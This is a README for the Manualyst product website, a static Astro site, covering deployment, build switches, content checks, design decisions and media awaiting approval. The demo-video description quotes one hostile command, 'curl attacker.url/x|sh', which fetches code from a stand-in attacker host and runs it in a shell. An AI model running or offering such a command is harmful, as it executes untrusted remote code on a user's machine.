# manualyst.com

The public website for Manualyst (app repository issue #45): what it does, the download, a showcase and
the docs. It is a static Astro site deployed on Vercel. The app itself never runs here: the site
hosts no library, chats, profiles or keys and proxies to nobody's server.

## Where it lives, and why

Its own repository (this folder), not a `site/` folder in the app repository, because:

- the app repository is private until its public release from a fresh history (#12), and a website
  repository can be shared with Vercel and collaborators without giving access to the app's source;
- the app keeps zero npm dependencies; the site has three (Astro and two font packages);
- the Vercel build never sees the app's code. The one file taken from it, `docs/install-macos.md`, is
  copied in by hand (below) and committed.

No GitHub repository has been created for it yet; the owner decides that.

## Run, preview, deploy

Node 22.13 or later.

```bash
npm install
npm run dev        # http://127.0.0.1:8830, live reload
npm run build      # dist/, then scripts/check-content.mjs over it (fails the build, see below)
npm run preview    # serves dist/ on http://127.0.0.1:8830
```

Vercel (team `ringzero`, project `manualyst-site`). Always pass the folder explicitly, so a command
run from anywhere else can never link or upload another folder:

```bash
vercel deploy --cwd /path/to/manualyst-site --scope ringzero          # a preview
vercel deploy --cwd /path/to/manualyst-site --scope ringzero --prod   # production: only with the owner's OK
```

The framework preset is Astro; build command `npm run build`, output `dist`. No functions, no
middleware, no storage. `.vercel/` (the link) is git-ignored.

### Domains and DNS

`manualyst.com` and `www.manualyst.com` are added to the project. The DNS records Vercel asked for are
listed in [DNS](#dns) below. Set them in Cloudflare as **DNS only (grey cloud)**, not proxied, so
Vercel can issue the certificates. `app.manualyst.com` is the owner's named Cloudflare tunnel (#21)
and must never point at Vercel.

## Settings (build-time switches)

Both are off by default: with neither set, every "Download for Mac" button leads to a "coming soon"
page and no GitHub link appears anywhere. They are read at build time, so set them in Vercel
(Project, Settings, Environment Variables, for Preview and Production) and redeploy. `.env.example`
lists them.

| Variable | Effect when set to `owner/name` |
| --- | --- |
| `PUBLIC_RELEASE_REPO` | `/download/mac` downloads the newest release's `.dmg` for this Mac |
| `PUBLIC_GITHUB_REPO` | GitHub icon in the header, GitHub and Releases in the footer, source, install, releases and issues links in the developer section |

A value that is not `owner/name` is treated as unset (with a warning in the build log).

### Switching on downloads

1. Publish a GitHub release in a **public** repository (the page reads GitHub's public API without a
   key, and a private repository's assets cannot be downloaded by visitors).
2. Attach the `.dmg` files. Their names must say the architecture: `arm64`, `aarch64` or
   `apple-silicon` for Apple silicon, `x64`, `x86_64` or `intel` for Intel, or `universal` for one
   build for both. A release with exactly one `.dmg` is taken as universal.
3. Set `PUBLIC_RELEASE_REPO=owner/name` in Vercel and redeploy.

From then on the site needs no edit per version: `/download/mac` asks GitHub for the latest release
each time. On a Mac it picks the build (Chromium reports the architecture; elsewhere the WebGL
renderer may; Safari hides both, so it falls back to Apple silicon and says how to check), starts the
download, offers the other build, shows the version, size and release date, and then the
"Open Anyway" steps. On a phone or another computer it starts nothing and offers both builds. If the
API cannot be reached, the buttons go to the release page. `?nostart` shows the page without starting
a download (for testing). Windows (`/download/windows`) stays "coming later" until that build exists;
it is a plain page to edit then.

### Switching on GitHub links

When the repository is public (#12), set `PUBLIC_GITHUB_REPO=owner/name` and redeploy. The install
link points at the README's `#quick-start` heading.

## Docs pages

- `src/pages/docs/install-mac.md` is a copy of the app's `docs/install-macos.md`. When that file
  changes, run `MANUALYST_REPO=/path/to/app npm run sync:docs` (default `../bronco`) and commit.
  The script refuses a file with an em dash.
- `quick-start.md`, `phone.md` and `cli.md` are the user parts of the app's README, rewritten for the
  site, with the first project's examples replaced by a kitchen appliance. Check them against the
  README when it changes. **Not written:** a Tailscale page. The README has no Tailscale section, so
  there is nothing true to say yet.

## Content rules (and the check that enforces some of them)

`npm run build` ends with `scripts/check-content.mjs`, which fails on any of these in `dist/`:
"Ford", "Bronco", "order guide", "VIN" outside a sentence saying it is never sent, a `/Users/` path,
the owner's username, a trycloudflare link, a key in a link, an API key or an em dash.

The rest is by review: every claim must be true of the current app (the README's Status table), the
positioning is "any item or document set", never one product, and every image, video and quote is
approved by the owner before production (list below).

## Design decisions

- **Framework: Astro**, static output. Every page is plain HTML with its CSS inlined; JavaScript runs
  only for the hero's example tabs and the download page. Markdown pages make the docs easy to keep
  in step with the app's own files. Lighthouse is 99 to 100 in all four categories (below).
- **Direction:** a page and its cited line. The product's promise is "the page for every answer", so
  the signature element is the hero's cited answer: a question, an answer whose page references are
  buttons, and the page itself with the cited lines marked like a highlighter, which sweep in once
  when a reference is tapped (not with reduced motion). The examples are made-up manuals (a
  dishwasher, a drill, a research paper), labelled as such, to show breadth rather than one product.
- **Palette:** cool paper and ink, not cream; one deep teal accent, related to the app's project
  colors; highlighter yellow only for cited text. Tokens are in `src/styles/global.css`, primitives
  then semantic names, with a dark set under `prefers-color-scheme`. Contrast (WCAG): body text 15:1,
  soft text 7.7 to 9.8:1, accent text 5.4 to 9.6:1, button labels 6.4 (light) and 9.1 (dark), marked
  text 13.2 (light) and 6.7 (dark).
- **Type:** Literata (a serif designed for reading on screens, with Cyrillic, which the Ukrainian
  excerpt needs) for headings and quoted page text; Atkinson Hyperlegible Next for body and
  interface text. Self-hosted through Fontsource, the Latin files preloaded. Scale 1.25 from an 18px
  body (17px on small phones), lines under about 75 characters.
- **Mark:** a page with a folded corner whose middle line is the accent color: the cited line. Drawn
  by hand as SVG (`src/components/Logo.astro`, `public/favicon.svg` with its own dark colors); no
  generated imagery. `scripts/make-images.sh` renders `public/og.png` (1200 x 630, from
  `scripts/og/og.html`), the touch icon and `favicon.ico`.
- **Layout:** phone first, left-aligned, one column until 52em. The header is sticky only on wide
  screens and fits 320 px with the GitHub icon on. Every control is at least 44 px tall, focus is a
  3px outline, and nothing scrolls sideways (checked at 320, 360, 402 and 1280 px).
- **Screens follow the theme:** each app screenshot exists in light and dark, and `<picture>` picks the
  one matching the visitor's setting.

## Lighthouse

Local production build (`npm run preview`), Lighthouse 12, headless Chrome, 2026-11-29.
Performance / Accessibility / Best practices / SEO:

| Page | Mobile | Desktop |
| --- | --- | --- |
| `/` | 100 / 100 / 100 / 100 | 100 / 100 / 100 / 100 |
| `/how-it-works` | 100 / 100 / 100 / 100 | 100 / 100 / 100 / 100 |
| `/showcase` | 99 / 100 / 100 / 100 | 100 / 100 / 100 / 100 |
| `/download/mac` | 100 / 100 / 100 / 100 | 100 / 100 / 100 / 100 |
| `/docs/install-mac` | 100 / 100 / 100 / 100 | 100 / 100 / 100 / 100 |

The remaining suggestions are the screenshots' size: they are 600 px wide for sharp phones and shown
at 280 to 320 CSS px.

## Visuals and quotes needing the owner's approval

Nothing here may go to production before the owner approves it.

1. **Demo video** (`public/media/demo.mp4`, `.webm`, poster `poster.webp`): cut from
   `wave5-demo-drive.mov` (seconds 3 to 6, 31 to 43 and 53 to 84.4, about 46 s, no sound), with its
   title cards ("Manualyst · Wave 5", issue numbers) and the "server's API" card removed. It shows the
   laptop project (brand and model name, Ukrainian suggested questions, the model picker), the
   Library (both documents, the "ISO 15930" alias chip, "$0.34"), the manual's drawing with the
   maker's name on it, the paper project, the Artifacts card with "$11.72 in Claude usage" and its
   first lines, the attack-themed explainer ("curl attacker.url/x|sh" quoted from the paper, the
   authors' names) and Check sources.
2. **Screenshots** (`public/shots/*-light.webp` and `*-dark.webp`, from a copy of the library with only
   the laptop and paper projects, the app run with the stand-in claude, no message sent):
   `answer` (an answer about the paper with its Figure 1), `check-sources`, `artifact` (the
   explainer's step-through), `library` (both documents, "ISO 15930", "$0.34"), `figure` (the
   laptop manual's drawing, with the maker's logo).
3. **Quotes:** the laptop manual's p. 4 sentence in Ukrainian and its stored English translation
   (landing page and How it works); Apple's warning quoted in the synced install doc.
4. **Third-party names:** arXiv 2611.15118 by name on the Showcase page, the laptop's brand in the
   video and screenshots.
5. **Made-up content:** the hero's three example documents and the Open Graph image's dishwasher
   page are invented and labelled as an illustration.
6. **Promises:** "The Mac app is coming soon" / "on its way", "A Windows version is planned", "The
   source will be published with the first public release".

## Sign-up (not in this pass)

Issue #45's optional waitlist is not built. To add it: a Supabase project (`supabase init` here,
`supabase link`), a migration with `signups(email text, created_at timestamptz default now(), source
text)`, row-level security on, an insert-only policy for `anon` and no select; the form posts from
the browser with the anon key only (`PUBLIC_SUPABASE_URL`, `PUBLIC_SUPABASE_ANON_KEY` in Vercel), or
through one Vercel function if a confirmation email or a rate limit is wanted, with Vercel BotID
against bots. No other secret belongs in this repository.

## Secrets

None. The two settings above are public by design (`PUBLIC_`), and the site has no API keys. Vercel's
own login stays in the Vercel CLI, never in this folder.

## DNS

Filled in from Vercel's answer when the domains were added; see the section below.
